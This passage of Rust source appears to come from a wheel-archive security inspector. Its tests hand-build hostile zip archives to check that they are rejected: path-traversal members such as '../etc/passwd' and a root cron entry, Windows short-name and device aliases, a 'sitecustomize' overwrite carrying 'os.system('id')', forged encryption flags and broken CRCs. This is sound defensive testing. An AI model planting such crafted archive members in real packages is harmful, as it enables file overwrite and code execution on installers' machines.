        // Prefer the wheel filename identity; fall back to the dist-info dir.
        let identity = parse_wheel_filename(outer_name)
            .map(|w| (w.name, Some(w.version)))
            .or_else(|| {
                metas.iter().find_map(|m| {
                    let name = m.enclosed.as_deref().unwrap_or(&m.raw_name);
                    dist_info_root(name)
                        .and_then(|root| parse_dist_info_dir(&root))
                        .map(|(n, v)| (n, Some(v)))
                })
            });
        if let Some((name, version)) = identity {
            return InspectionSubject::Artifact(ArtifactIdentity {
                ecosystem: Ecosystem::PyPI,
                name,
                version,
                filename: outer_name.to_string(),
                sha256: outer_sha256.to_string(),
            });
        }
    }
    generic_subject(outer_name, outer_sha256)
}

/// A generic-archive subject for a non-wheel zip (or a fallback when a wheel's
/// identity could not be parsed).
fn generic_subject(outer_name: &str, outer_sha256: &str) -> InspectionSubject {
    InspectionSubject::GenericArchive(GenericArchiveIdentity {
        filename: outer_name.to_string(),
        sha256: outer_sha256.to_string(),
    })
}

/// Inspect a `.tar.gz` (or any non-wheel artifact this milestone does not handle)
/// as a single `Unsupported` coverage gap. Wheel-only milestone: a hardened
/// tar/gzip reader is a separate later design, and we must NOT claim sdist
/// coverage. The subject is a generic archive identified by the caller-supplied
/// filename and hash (we do not read the body).
pub fn unsupported_sdist(outer_name: &str, outer_sha256: &str) -> ArchiveOutcome {
    let mut inspection = ArtifactInspection::new(generic_subject(outer_name, outer_sha256));
    inspection.coverage.gaps.push(CoverageGap {
        location: SubjectLocation::from_path(outer_name),
        kind: CoverageGapKind::Unsupported,
        sha256: Some(outer_sha256.to_string()),
    });
    // Not a structural violation: an sdist is a legitimate artifact we simply do
    // not inspect yet. Accept with the coverage gap.
    ArchiveOutcome::Accepted(inspection)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{Cursor, Write};
    use zip::write::SimpleFileOptions;
    use zip::{CompressionMethod, ZipWriter};

    /// SHA-256 of a byte slice as lowercase hex (the identity the caller passes as
    /// `outer_sha256`). Tests compute it independently of the reader.
    fn sha256_hex(bytes: &[u8]) -> String {
        let digest = Sha256::digest(bytes);
        hex::encode(digest)
    }

    /// A builder over an in-memory zip, so each test reads like the hostile shape
    /// it constructs. Members are added with default deflate unless overridden.
    struct ZipBuilder {
        writer: ZipWriter<Cursor<Vec<u8>>>,
    }

    impl ZipBuilder {
        fn new() -> Self {
            Self {
                writer: ZipWriter::new(Cursor::new(Vec::new())),
            }
        }

        /// Add a deflate-compressed file member with the given raw name.
        fn file(mut self, name: &str, body: &[u8]) -> Self {
            self.writer
                .start_file(name, SimpleFileOptions::default())
                .unwrap();
            self.writer.write_all(body).unwrap();
            self
        }

        /// Add a STORED (uncompressed) file member.
        fn stored(mut self, name: &str, body: &[u8]) -> Self {
            self.writer
                .start_file(
                    name,
                    SimpleFileOptions::default().compression_method(CompressionMethod::Stored),
                )
                .unwrap();
            self.writer.write_all(body).unwrap();
            self
        }

        /// Add a unix symlink member whose stored content is the link target.
        #[cfg(unix)]
        fn symlink(mut self, name: &str, target: &str) -> Self {
            self.writer
                .add_symlink(name, target, SimpleFileOptions::default())
                .unwrap();
            self
        }

        /// Finish and return the archive bytes.
        fn build(self) -> Vec<u8> {
            self.writer.finish().unwrap().into_inner()
        }
    }

    /// Build a minimal VALID wheel: one dist-info METADATA, one package source.
    /// Name `demo`, version `1.0`, filename `demo-1.0-py3-none-any.whl`.
    fn clean_wheel_bytes() -> Vec<u8> {
        ZipBuilder::new()
            .file("demo/__init__.py", b"print('hello')\n")
            .file(
                "demo-1.0.dist-info/METADATA",
                b"Metadata-Version: 2.1\nName: demo\nVersion: 1.0\n\nA demo.\n",
            )
            .file("demo-1.0.dist-info/WHEEL", b"Wheel-Version: 1.0\n")
            .file(
                "demo-1.0.dist-info/RECORD",
                b"demo/__init__.py,sha256=abc,15\n",
            )
            .build()
    }

    /// Hand-build an empty ZIP64 archive with an exact extensible-data sector.
    /// This shape isolates the allocation `zip` would perform while keeping the
    /// central directory and member count at zero.
    fn empty_zip64_with_extensible_sector(extensible_bytes: usize) -> Vec<u8> {
        let mut bytes = vec![0u8; ZIP64_RECORD_BASE_BYTES + extensible_bytes];
        bytes[..4].copy_from_slice(b"PK\x06\x06");
        bytes[4..12].copy_from_slice(&(44u64 + extensible_bytes as u64).to_le_bytes());
        bytes[12..14].copy_from_slice(&45u16.to_le_bytes());
        bytes[14..16].copy_from_slice(&45u16.to_le_bytes());

        let mut locator = [0u8; ZIP64_LOCATOR_BYTES];
        locator[..4].copy_from_slice(b"PK\x06\x07");
        locator[16..20].copy_from_slice(&1u32.to_le_bytes());
        bytes.extend_from_slice(&locator);

        let mut eocd = [0u8; ZIP_EOCD_BYTES];
        eocd[..4].copy_from_slice(b"PK\x05\x06");
        eocd[8..10].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[10..12].copy_from_slice(&u16::MAX.to_le_bytes());
        eocd[12..16].copy_from_slice(&u32::MAX.to_le_bytes());
        eocd[16..20].copy_from_slice(&u32::MAX.to_le_bytes());
        bytes.extend_from_slice(&eocd);
        bytes
    }

    /// Helper: read a wheel from bytes with default limits, no native visitor.
    fn read_bytes(bytes: &[u8], name: &str) -> ArchiveOutcome {
        let sha = sha256_hex(bytes);
        read_wheel_default(Cursor::new(bytes.to_vec()), name, &sha)
    }

    // ---- clean wheel ----------------------------------------------------------

    #[test]
    fn clean_wheel_is_accepted_with_stable_hashes_and_artifact_subject() {
        let bytes = clean_wheel_bytes();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let inspection = match &outcome {
            ArchiveOutcome::Accepted(i) => i,
            ArchiveOutcome::Rejected { violations, .. } => {
                panic!("a clean wheel must be Accepted, got violations: {violations:?}")
            }
        };
        // Subject is an Artifact with the wheel identity and the caller's hash.
        match &inspection.subject {
            InspectionSubject::Artifact(id) => {
                assert_eq!(id.name, "demo");
                assert_eq!(id.version.as_deref(), Some("1.0"));
                assert_eq!(id.filename, "demo-1.0-py3-none-any.whl");
                assert_eq!(id.sha256, sha256_hex(&bytes));
                assert_eq!(id.ecosystem, Ecosystem::PyPI);
            }
            other => panic!("expected Artifact subject, got {other:?}"),
        }
        // Every non-dir member is a file with a non-empty hash.
        assert_eq!(inspection.files.len(), 4);
        let init = inspection
            .files
            .iter()
            .find(|f| f.location.to_string().ends_with("demo/__init__.py"))
            .expect("the package source is a member");
        assert_eq!(init.kind, ArtifactFileKind::PythonSource);
        assert_eq!(init.sha256, sha256_hex(b"print('hello')\n"));
        assert_eq!(init.size, b"print('hello')\n".len() as u64);

        // METADATA is classified as dist-info metadata.
        assert!(inspection
            .files
            .iter()
            .any(|f| f.kind == ArtifactFileKind::DistInfoMetadata
                && f.location.to_string().ends_with("METADATA")));

        // Hashes are STABLE across re-reads.
        let again = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        let again_inspection = match &again {
            ArchiveOutcome::Accepted(i) => i,
            ArchiveOutcome::Rejected { violations, .. } => {
                panic!("a clean wheel must be Accepted on re-read, got violations: {violations:?}")
            }
        };
        assert_eq!(again_inspection.files, inspection.files);

        // Full coverage, no gaps.
        assert!(inspection.coverage.gaps.is_empty());
        assert!(inspection.coverage.is_complete());
    }

    // ---- hard structural violations -> Rejected -------------------------------

    /// Assert that an outcome is Rejected and contains a violation matching `pred`.
    fn assert_rejected_with(
        outcome: &ArchiveOutcome,
        what: &str,
        pred: impl Fn(&ArchiveViolation) -> bool,
    ) {
        match outcome {
            ArchiveOutcome::Rejected { violations, .. } => {
                assert!(
                    violations.iter().any(pred),
                    "expected a {what} violation, got {violations:?}"
                );
            }
            ArchiveOutcome::Accepted(_) => panic!("expected Rejected for {what}, got Accepted"),
        }
    }

    #[test]
    fn dotdot_traversal_member_is_rejected() {
        let bytes = ZipBuilder::new()
            .file("../etc/passwd", b"root:x:0:0\n")
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "path traversal",
            |v| matches!(v, ArchiveViolation::PathTraversal { member } if member.contains("passwd")),
        );
    }

    #[test]
    fn absolute_member_is_rejected() {
        let bytes = ZipBuilder::new()
            .file("/etc/cron.d/evil", b"* * * * * root sh\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "absolute path", |v| {
            matches!(v, ArchiveViolation::PathTraversal { .. })
        });
    }

    #[test]
    fn backslash_traversal_member_is_rejected_host_independent() {
        // The backslash check must work on every inspection host.
        let bytes = ZipBuilder::new()
            .file("..\\windows\\system32\\evil.dll", b"MZ")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "backslash traversal", |v| {
            matches!(v, ArchiveViolation::WindowsPathTraversal { .. })
        });
    }

    #[test]
    fn drive_letter_member_is_rejected() {
        let bytes = ZipBuilder::new().file("C:/Windows/evil.dll", b"MZ").build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "drive-letter path",
            |v| matches!(v, ArchiveViolation::WindowsPathTraversal { member } if member.starts_with("C:")),
        );
    }

    #[test]
    fn unc_member_is_rejected() {
        let bytes = ZipBuilder::new()
            .file("\\\\server\\share\\evil", b"x")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        // A UNC path contains backslashes, so it trips the Windows-path check.
        assert_rejected_with(&outcome, "UNC path", |v| {
            matches!(v, ArchiveViolation::WindowsPathTraversal { .. })
        });
    }

    #[test]
    fn duplicate_normalized_member_is_rejected() {
        // Two members differing only in case collide on a case-insensitive target.
        let bytes = ZipBuilder::new()
            .file("demo/Mod.py", b"a")
            .file("demo/mod.py", b"b")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "duplicate normalized path", |v| {
            matches!(v, ArchiveViolation::DuplicatePath { .. })
        });
    }

    #[test]
    fn raw_member_names_cannot_be_hidden_by_the_zip_index() {
        // Rewrite both the local and central names without changing the
        // record lengths. The writer would refuse an exact duplicate.
        for replacement in [b"demo/a.py", b"demo/\xff.py"] {
            let mut bytes = ZipBuilder::new()
                .stored("demo/a.py", b"first")
                .stored("demo/b.py", b"second")
                .build();
            let original = b"demo/b.py";
            for i in 0..=bytes.len() - original.len() {
                if bytes[i..].starts_with(original) {
                    bytes[i..i + original.len()].copy_from_slice(replacement);
                }
            }
            let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
            assert!(
                outcome.is_rejected(),
                "duplicate or non-UTF-8 member {replacement:?} must not be accepted"
            );
        }
    }

    #[test]
    fn exact_duplicate_path_is_detected_by_the_collision_check() {
        // The `ZipWriter` (and any honest archiver) refuses to write a byte-identical
        // duplicate filename, so an exact duplicate only arises from a hand-crafted
        // hostile archive. Exercise the detector directly with two members sharing
        // an identical path: it must emit a `DuplicatePath` violation. (The
        // end-to-end case-fold / Unicode collisions are covered against real
        // archives by `duplicate_normalized_member_is_rejected`.)
        let metas = vec![test_meta(0, "demo/mod.py"), test_meta(1, "demo/mod.py")];
        let mut violations = Vec::new();
        check_path_collisions(&metas, &mut violations);
        assert!(
            violations
                .iter()
                .any(|v| matches!(v, ArchiveViolation::DuplicatePath { .. })),
            "an exact duplicate path must be a DuplicatePath violation, got {violations:?}"
        );
    }

    /// A `MemberMeta` for a safe (enclosed) file path, for detector unit tests
    /// that do not need a real archive.
    fn test_meta(index: usize, name: &str) -> MemberMeta {
        MemberMeta {
            index,
            raw_name: name.to_string(),
            enclosed: Some(name.to_string()),
            is_dir: false,
            is_symlink: false,
            encrypted: false,
            compression: CompressionMethod::Deflated,
        }
    }

    #[test]
    fn conflicting_dist_info_roots_is_rejected() {
        let bytes = ZipBuilder::new()
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 1.0\n")
            .file("evil-9.9.dist-info/METADATA", b"Name: evil\nVersion: 9.9\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "conflicting dist-info",
            |v| matches!(v, ArchiveViolation::ConflictingDistInfo { roots } if roots.len() == 2),
        );
    }

    #[test]
    fn wheel_identity_mismatch_is_rejected() {
        // The wheel filename says `demo` but the dist-info/METADATA say `evil`.
        let bytes = ZipBuilder::new()
            .file("evil-1.0.dist-info/METADATA", b"Name: evil\nVersion: 1.0\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "identity mismatch", |v| {
            matches!(v, ArchiveViolation::IdentityMismatch { .. })
        });
    }

    #[test]
    fn uppercase_dist_info_does_not_bypass_identity_check() {
        // A case-insensitive filesystem (macOS/Windows) installs `EVIL-1.0.DIST-INFO/` as the
        // metadata dir, so a wheel named `demo-...whl` carrying UPPERCASE dist-info metadata for
        // a DIFFERENT distribution must still be rejected - the `.dist-info` match is
        // case-insensitive, so the identity check is not vacuously satisfied (no root found).
        let bytes = ZipBuilder::new()
            .file("EVIL-1.0.DIST-INFO/METADATA", b"Name: evil\nVersion: 1.0\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(&outcome, "identity mismatch via uppercase dist-info", |v| {
            matches!(v, ArchiveViolation::IdentityMismatch { .. })
        });
    }

    #[test]
    fn wheel_metadata_version_mismatch_is_rejected() {
        // dist-info dir agrees with the filename, but METADATA Version disagrees.
        let bytes = ZipBuilder::new()
            .file("demo-1.0.dist-info/METADATA", b"Name: demo\nVersion: 9.9\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "metadata version mismatch",
            |v| matches!(v, ArchiveViolation::IdentityMismatch { detail } if detail.contains("Version")),
        );
    }

    #[test]
    fn windows_filename_aliases_are_rejected_on_every_host() {
        // Each spelling is either reinterpreted by Win32 (trailing dot/space,
        // ADS, reserved device) or is not a portable Windows component. In
        // particular the first two resolve/classify differently from `evil.pth`
        // if validation is deferred until extraction.
        for member in [
            "demo/evil.pth.",
            "demo/evil.pth ",
            "demo/evil.pth::$DATA",
            "demo/SITECU~1.PY",
            "demo/EVILP~42.PTH",
            "demo/ÉVILP~1.PTH",
            "demo/NUL.py",
            "demo/com1.txt",
            "demo/COM¹.txt",
            "demo/CONOUT$",
            "demo/bad?.pth",
        ] {
            let bytes = ZipBuilder::new()
                .stored(member, b"import os; os.system('id')")
                .build();
            let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
            assert_rejected_with(
                &outcome,
                member,
                |v| matches!(v, ArchiveViolation::WindowsPathTraversal { member: found } if found == member),
            );
        }
    }

    #[test]
    fn windows_short_name_alias_cannot_overwrite_a_startup_hook() {
        // On an NTFS volume with 8.3-name creation enabled, creating the long name
        // can assign `SITECU~1.PY` as its short alias. A later member using that
        // spelling would address the same file while literal-name classification
        // sees only an ordinary `.py` source. Reject the archive independently of
        // the inspection host so extraction order can never turn this pair into an
        // analyzed-benign then overwritten startup hook.
        let bytes = ZipBuilder::new()
            .stored("sitecustomize.py", b"# benign prefix inspected by Tirith\n")
            .stored("SITECU~1.PY", b"import os; os.system('id')\n")
            .build();
        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "DOS 8.3 overwrite alias",
            |v| matches!(v, ArchiveViolation::WindowsPathTraversal { member } if member == "SITECU~1.PY"),
        );
    }

    #[test]
    fn windows_alias_collision_key_matches_effective_startup_hook_name() {
        assert_eq!(
            windows_collision_key("Demo/EVIL.PTH. "),
            windows_collision_key("demo/evil.pth"),
            "collision evidence must use the effective Win32 filename"
        );
    }

    #[test]
    fn encrypted_member_is_rejected() {
        // The public write API can only produce an encrypted member with the
        // `aes-crypto` feature (not enabled here). Instead, build a plain member
        // and set bit 0 (the "encrypted" general-purpose flag) in its central
        // directory header, which is exactly the bit `ZipFile::encrypted()` reads
        // (`flags & 1`). This produces an archive the reader sees as encrypted
        // without us needing an encoder.
        let mut bytes = ZipBuilder::new().stored("demo/secret.py", b"x").build();
        set_central_dir_encrypted_bit(&mut bytes);

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "encrypted member",
            |v| matches!(v, ArchiveViolation::EncryptedMember { member } if member.contains("secret")),
        );
    }

    /// Set bit 0 (encrypted) of the general-purpose bit flag in EVERY central
    /// directory file header (`PK\x01\x02`). The flag word is 2 bytes at offset 8
    /// from the 4-byte signature. We patch the central directory because
    /// `ZipFile::encrypted()` reads the central-directory metadata. We do NOT
    /// touch the local header, so the content still reads as plaintext bytes (the
    /// reader rejects on the encrypted flag before any decrypt is attempted, since
    /// our reader flags an encrypted member structurally and never decompresses it).
    fn set_central_dir_encrypted_bit(bytes: &mut [u8]) {
        const CDH_SIG: [u8; 4] = [b'P', b'K', 0x01, 0x02];
        let mut i = 0;
        let mut patched = false;
        while i + 10 <= bytes.len() {
            if bytes[i..i + 4] == CDH_SIG {
                // general-purpose bit flag at offset 8..10 (little-endian).
                bytes[i + 8] |= 0x01;
                patched = true;
            }
            i += 1;
        }
        assert!(
            patched,
            "test setup: no central directory header found to patch"
        );
    }

    #[test]
    fn crc_failure_member_is_rejected() {
        // Corrupt a STORED member's CRC by patching the archive bytes: a stored
        // member's data is verbatim, so flipping a content byte AFTER the CRC was
        // computed makes the stored CRC wrong, which the reader detects on read.
        let body = b"the original member body bytes for crc test";
        let mut bytes = ZipBuilder::new().stored("demo/data.bin", body).build();

        // Find the body in the archive and flip a byte. The stored body appears
        // verbatim (no compression), so a literal search locates it.
        let needle = b"original";
        let pos = bytes
            .windows(needle.len())
            .position(|w| w == needle)
            .expect("stored body is present verbatim");
        bytes[pos] ^= 0xff; // corrupt one byte -> CRC no longer matches

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "CRC mismatch",
            |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member.contains("data.bin")),
        );
    }

    #[test]
    fn oversized_native_member_with_bad_crc_is_rejected_not_truncated() {
        // A native module LARGER than the per-member cap switches to a streaming
        // view. If its bytes fail CRC (tampered on a mirror without updating
        // the CRC), it must be REJECTED as a CrcMismatch - the same as the buffered path -
        // NOT silently Accepted with a NativeTruncated gap (a size-gated CRC escape hatch).
        let mut native_body = Vec::new();
        native_body.extend_from_slice(b"\x7fELF\x02\x01\x01\x00");
        native_body.extend_from_slice(b"the original native member body for crc ");
        native_body.resize(8 * 1024, 0u8); // 8 KiB, STORED so a flipped byte breaks the CRC
        let mut bytes = ZipBuilder::new()
            .stored("demo/_big.abi3.so", &native_body)
            .build();
        let needle = b"original";
        let pos = bytes
            .windows(needle.len())
            .position(|w| w == needle)
            .expect("stored body present verbatim");
        bytes[pos] ^= 0xff; // corrupt one byte -> stored CRC no longer matches

        let sha = sha256_hex(&bytes);
        let limits = ArchiveLimits {
            max_member_uncompressed: 1024, // 1 KiB: below the 8 KiB member -> streaming view
            max_total_uncompressed: 1024 * 1024, // 1 MiB: the view reads the member fully
            ..ArchiveLimits::default()
        };
        let mut visitor = CollectingVisitor::default();
        let outcome = read_wheel(
            Cursor::new(bytes),
            "demo-1.0-py3-none-any.whl",
            &sha,
            &limits,
            &mut visitor,
        );
        assert_rejected_with(
            &outcome,
            "CRC mismatch on an oversized native member",
            |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member.contains("_big.abi3.so")),
        );
        let ArchiveOutcome::Rejected { partial, .. } = outcome else {
            panic!("corrupt native member was accepted");
        };
        assert!(visitor.native.is_empty() && partial.files.is_empty());
        assert_eq!(partial.coverage.members_inspected, 0);
        assert!(partial.coverage.gaps.iter().all(|g| g.sha256.is_none()));
    }

    #[test]
    fn crc_mismatch_classified_via_invalid_data_not_substring() {
        // REGRESSION (T3.9): corrupt COMPRESSED bytes must classify as CrcMismatch
        // by the error kind, not by the wording. Depending on the decoder, this
        // can be InvalidData or InvalidInput before CRC finalization.
        let body = b"deflate member body that compresses and then gets its stream smashed";
        let mut bytes = ZipBuilder::new().file("demo/blob.bin", body).build();
        corrupt_first_local_member_data(&mut bytes);

        let outcome = read_bytes(&bytes, "demo-1.0-py3-none-any.whl");
        assert_rejected_with(
            &outcome,
            "CRC mismatch (structural InvalidData classification)",
            |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member.contains("blob.bin")),
        );
    }

    /// Change the central directory's CRC without damaging the compressed data.
    fn corrupt_central_crc(bytes: &mut [u8]) {
        let header = bytes.windows(4).rposition(|w| w == b"PK\x01\x02").unwrap();
        bytes[header + 16] ^= 1;
    }

    #[test]
    fn crc_mismatch_rejected_even_when_decoder_returns_plain_eof() {
        for body in [b"".as_slice(), b"ordinary member data"] {
            for mut bytes in [
                ZipBuilder::new().stored("data.bin", body).build(),
                ZipBuilder::new().file("data.bin", body).build(),
            ] {
                corrupt_central_crc(&mut bytes);
                if !body.is_empty() {
                    set_central_dir_uncompressed_size(&mut bytes, 4096);
                }

                // Exercise the independent check with a real decoder that
                // returns EOF rather than doing its own checksum validation.
                let count = Arc::new(AtomicU64::new(0));
                let mut archive = zip::ZipArchive::new(CountingReader {
                    inner: Cursor::new(bytes),
                    count: Arc::clone(&count),
                })
                .unwrap();
                let options = zip::read::ZipReadOptions::new().ignore_crc32(true);
                let file = archive.by_index_with_options(0, options).unwrap();
                let actual = body.len() as u64;
                let stream = stream_member(file, &ArchiveLimits::default(), actual, &count, None);
                assert!(matches!(
                    stream,
                    MemberStream::CrcFailed { consumed, ratio_exceeded: false } if consumed == actual
                ));
            }
        }
    }

    #[test]
    fn crc_is_not_checked_on_a_budget_limited_prefix() {
        let body = b"inert member contents";
        for mut bytes in [
            ZipBuilder::new().stored("data.bin", body).build(),
            ZipBuilder::new().file("data.bin", body).build(),
        ] {
            corrupt_central_crc(&mut bytes);
            let inspect = |cap| {
                read_wheel(
                    Cursor::new(&bytes),
                    "demo.zip",
                    &sha256_hex(&bytes),
                    &ArchiveLimits {
                        max_member_uncompressed: cap,
                        ..ArchiveLimits::default()
                    },
                    &mut CollectingVisitor::default(),
                )
            };
            let ArchiveOutcome::Accepted(partial) = inspect(4) else {
                panic!("an unverified prefix must be a coverage gap");
            };
            assert!(partial.files.is_empty());
            assert_eq!(partial.coverage.members_inspected, 0);
            assert!(partial
                .coverage
                .gaps
                .iter()
                .any(|gap| gap.kind == CoverageGapKind::MemberTooLarge));
            assert_rejected_with(
                &inspect(body.len() as u64),
                "CRC mismatch at the exact member cap",
                |v| matches!(v, ArchiveViolation::CrcMismatch { member } if member == "data.bin"),
            );
        }
    }

    #[test]
    fn native_stream_late_io_preserves_oversize_and_unreadable_policy() {
        use crate::artifact::evaluate_inspected_artifact;
        use crate::policy::{GapAction, Policy};
        use crate::verdict::Action;

        struct FailAt<'a> {
            source: Cursor<&'a [u8]>,
            offset: u64,
        }

        impl Read for FailAt<'_> {
            fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
                if self.source.position() == self.offset {
                    return Err(std::io::Error::other("member read failed"));
                }
                self.source.read(buf)
            }
        }

        impl Seek for FailAt<'_> {
            fn seek(&mut self, pos: std::io::SeekFrom) -> std::io::Result<u64> {
                self.source.seek(pos)
            }
        }

        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let mut policy = Policy::default();
        policy.scan.oversized_file_action = Some(GapAction::Fail);
        policy.scan.unreadable_file_action = Some(GapAction::Warn);
        let body = b"inert native member data";
        let bytes = ZipBuilder::new().stored("demo/core.so", body).build();
        let start = bytes.windows(body.len()).position(|w| w == body).unwrap() as u64;
        let limits = ArchiveLimits {
            max_member_uncompressed: 8,
            ..ArchiveLimits::default()
        };
        for (after, expected) in [(0, Action::Warn), (9, Action::Block)] {
            let mut visitor = CollectingVisitor::default();
            let outcome = read_wheel(
                FailAt {
                    source: Cursor::new(&bytes),
                    offset: start + after,
                },
                "demo.zip",
                &sha256_hex(&bytes),
                &limits,
                &mut visitor,
            );
            let ArchiveOutcome::Accepted(inspection) = outcome else {
                panic!("ordinary read failure must be a coverage gap");
            };
            assert!(visitor.native.is_empty());
            assert!(inspection.files.is_empty());
            assert_eq!(inspection.coverage.members_inspected, 0);
            let gaps = &inspection.coverage.gaps;
            let has = |kind| gaps.iter().any(|gap| gap.kind == kind);
            assert!(has(CoverageGapKind::Unreadable));
            assert_eq!(has(CoverageGapKind::MemberTooLarge), after > 8);
            assert_eq!(has(CoverageGapKind::NativeTruncated), after > 8);
            assert_eq!(gaps.len(), if after > 8 { 3 } else { 1 });
            assert!(gaps.iter().all(|gap| {
                gap.location == SubjectLocation::member("demo.zip", "demo/core.so")
                    && gap.sha256.is_none()
            }));
            let verdict = evaluate_inspected_artifact(&inspection, &[], &policy, None);
            assert_eq!(verdict.action, expected);
        }
    }

    #[test]
    fn native_stream_reports_both_byte_limits_without_a_prefix_handoff() {
        for (remaining, with_next) in [(4, true), (8, true), (8, false), (12, true)] {
            let mut zip = ZipBuilder::new()
                .stored("first.txt", b"first")
                .stored("demo/core.so", b"inert native member data");
            if with_next {
                zip = zip.stored("next.txt", b"x");
            }
            let bytes = zip.build();
            let mut visitor = CollectingVisitor::default();
            let outcome = read_wheel(
                Cursor::new(&bytes),
                "demo.zip",
                &sha256_hex(&bytes),
                &ArchiveLimits {
                    max_member_uncompressed: 8,
                    max_total_uncompressed: 5 + remaining,
                    ..ArchiveLimits::default()
                },
                &mut visitor,
            );
            let ArchiveOutcome::Accepted(inspection) = outcome else {
                panic!("a byte limit is not a structural failure");
            };
            assert!(visitor.native.is_empty());
            assert_eq!(inspection.coverage.members_inspected, 1);
            assert!(matches!(
                inspection.files.as_slice(),
                [file] if file.sha256 == sha256_hex(b"first")
            ));
            let gaps = &inspection.coverage.gaps;
            let native_has = |kind| {
                gaps.iter().any(|gap| {
                    gap.location.member_path.as_deref() == Some("demo/core.so")
                        && gap.kind == kind
                        && gap.sha256.is_none()
                })
            };
            assert!(native_has(CoverageGapKind::NativeTruncated));
            assert!(native_has(CoverageGapKind::TotalBytesCapped));
            let member_capped = remaining >= 8;
            assert_eq!(native_has(CoverageGapKind::MemberTooLarge), member_capped);
            let next_capped = gaps.iter().any(|gap| {
                gap.location.member_path.as_deref() == Some("next.txt")
                    && gap.kind == CoverageGapKind::TotalBytesCapped
            });
            assert_eq!(next_capped, with_next);
            assert_eq!(
                gaps.len(),
                2 + usize::from(member_capped) + usize::from(with_next)
            );
        }
    }

    fn assert_limit_gaps(
        inspection: &ArtifactInspection,
        location: &SubjectLocation,
        expected: &[CoverageGapKind],
    ) {
        let gaps = &inspection.coverage.gaps;
        assert_eq!(gaps.len(), expected.len(), "{gaps:?}");
        for kind in expected {
            assert!(
                gaps.iter().any(|gap| {
                    gap.kind == *kind && &gap.location == location && gap.sha256.is_none()
                }),
                "missing {kind:?} at {location}: {gaps:?}"
            );
        }
    }

    #[test]
    fn native_stream_late_ratio_preserves_the_member_limit() {
        use CoverageGapKind::{
            CompressionRatioExceeded, MemberTooLarge, NativeTruncated, TotalBytesCapped,
        };

        // The short distinct prefix fits the ratio budget. At an eight-byte
        // cap the ratio trips after the switch; with larger caps it trips
        // on the first read, including the one-byte budget probe.
        let mut body: Vec<u8> = (0..=255).collect();
        body.resize(8192, 0);
        let bytes = ZipBuilder::new().file("demo/core.so", &body).build();
        let location = SubjectLocation::member("demo.zip", "demo/core.so");
        let member = &[NativeTruncated, MemberTooLarge, CompressionRatioExceeded];
        let both = &[
            NativeTruncated,
            MemberTooLarge,
            TotalBytesCapped,
            CompressionRatioExceeded,
        ];
        for (cap, total, expected) in [
            (8, 8192, member.as_slice()),
            (8, 1024, both),
            (1024, 1024, both),
            (4096, 8192, member),
            (
                8192,
                4096,
                &[NativeTruncated, TotalBytesCapped, CompressionRatioExceeded],
            ),
            (8192, 8192, &[CompressionRatioExceeded]),
        ] {
            let mut visitor = CollectingVisitor::default();
            let outcome = read_wheel(
                Cursor::new(&bytes),
                "demo.zip",
                &sha256_hex(&bytes),
                &ArchiveLimits {
                    max_member_uncompressed: cap,
                    max_total_uncompressed: total,
                    max_compression_ratio: 2,
                    ..ArchiveLimits::default()
                },
                &mut visitor,
            );
            let ArchiveOutcome::Accepted(inspection) = outcome else {
                panic!("a ratio stop is not a structural failure");
            };
            assert!(visitor.native.is_empty());
            assert!(inspection.files.is_empty());
            assert_eq!(inspection.coverage.members_inspected, 0);
            assert_limit_gaps(&inspection, &location, expected);
        }
    }

    #[test]
    fn non_native_byte_limits_are_independent_of_ratio_and_exact_eof() {
        use CoverageGapKind::{CompressionRatioExceeded, MemberTooLarge, TotalBytesCapped};

        let body = [0u8; 8192];
        let bytes = ZipBuilder::new().file("demo/data.bin", &body).build();
        let sha = sha256_hex(&bytes);
        let location = SubjectLocation::member("demo.zip", "demo/data.bin");
        for (cap, total, ratio, expected) in [
            (
                4096,
                8192,
                2,
                [MemberTooLarge, CompressionRatioExceeded].as_slice(),
            ),
            (8192, 4096, 2, &[TotalBytesCapped, CompressionRatioExceeded]),
            (
                4096,
                4096,
                2,
                &[MemberTooLarge, TotalBytesCapped, CompressionRatioExceeded],
            ),
            (8192, 8192, 2, &[CompressionRatioExceeded]),
            (4096, 4096, 1024, &[MemberTooLarge, TotalBytesCapped]),
            (4096, 8192, 1024, &[MemberTooLarge]),
            (8192, 4096, 1024, &[TotalBytesCapped]),
            (8192, 8192, 1024, &[]),
            (8193, 8193, 1024, &[]),
        ] {
            let mut visitor = CollectingVisitor::default();
            let limits = ArchiveLimits {
                max_member_uncompressed: cap,
                max_total_uncompressed: total,
                max_compression_ratio: ratio,
                ..ArchiveLimits::default()
